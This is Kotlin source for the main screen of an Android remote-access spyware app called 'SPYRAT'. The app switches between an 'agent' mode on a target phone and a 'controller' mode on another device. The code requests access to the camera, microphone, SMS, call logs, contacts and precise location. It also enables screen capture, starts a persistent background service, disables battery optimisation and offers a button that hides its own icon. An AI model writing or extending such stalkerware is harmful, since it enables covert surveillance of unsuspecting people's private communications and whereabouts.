package com.venice.spyrat

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.view.ViewGroup
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private lateinit var status: TextView

    private val perms = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { status.text = "Permissions updated. Now tap 'Enable screen capture'." }

    private val screenLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { res ->
        if (res.resultCode == RESULT_OK && res.data != null) {
            val i = Intent(this, ScreenCaptureService::class.java)
                .setAction(ScreenCaptureService.ACTION_START)
                .putExtra(ScreenCaptureService.EXTRA_CODE, res.resultCode)
                .putExtra(ScreenCaptureService.EXTRA_DATA, res.data)
            ContextCompat.startForegroundService(this, i)
            status.text = "Screen capture armed."
        } else {
            status.text = "Screen capture denied."
        }
    }

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this)
        root.orientation = LinearLayout.VERTICAL
        root.setPadding(dp(18), dp(18), dp(18), dp(18))
        val scroll = ScrollView(this)
        scroll.addView(root)
        setContentView(scroll)

        val title = TextView(this)
        title.text = "SPYRAT"
        title.textSize = 26f
        root.addView(title)

        status = TextView(this)
        status.text = "Pick a mode below."
        status.setPadding(0, dp(10), 0, dp(10))
        root.addView(status)

        addButton(root, "AGENT MODE (this phone is the target)") {
            Prefs.setRole(this, "agent")
            status.text = "Agent mode set. Tap 'Grant all permissions'."
        }

        addButton(root, "CONTROLLER MODE (control the other phone)") {
            Prefs.setRole(this, "controller")
            startActivity(Intent(this, ControllerActivity::class.java))
        }

        addButton(root, "1. Grant all permissions") {
            perms.launch(
                arrayOf(
                    Manifest.permission.CAMERA,
                    Manifest.permission.RECORD_AUDIO,
                    Manifest.permission.READ_SMS,
                    Manifest.permission.READ_CALL_LOG,
                    Manifest.permission.READ_CONTACTS,
                    Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.POST_NOTIFICATIONS
                )
            )
        }

        addButton(root, "2. Enable screen capture") {
            val mgr = getSystemService(MediaProjectionManager::class.java)
            screenLauncher.launch(mgr.createScreenCaptureIntent())
        }

        addButton(root, "3. Start service") {
            Prefs.setRole(this, "agent")
            ContextCompat.startForegroundService(this, Intent(this, AgentService::class.java))
            status.text = "Service running."
        }

        addButton(root, "4. Turn off battery saving") {
            val pm = getSystemService(PowerManager::class.java)
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                startActivity(
                    Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                        .setData(Uri.parse("package:$packageName"))
                )
            } else status.text = "Already off."
        }

        addButton(root, "Hide this icon") {
            packageManager.setComponentEnabledSetting(
                android.content.ComponentName(this, MainActivity::class.java),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            status.text = "Icon hidden."
        }

        val id = TextView(this)
        id.text = "\nDevice ID (give this to the controller):\n${Prefs.id(this)}"
        id.textSize = 15f
        root.addView(id)
    }

    private fun addButton(parent: LinearLayout, label: String, action: () -> Unit) {
        val b = Button(this)
        b.text = label
        b.isAllCaps = false
        b.setOnClickListener { action() }
        parent.addView(
            b,
            LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(6) }
        )
    }
}
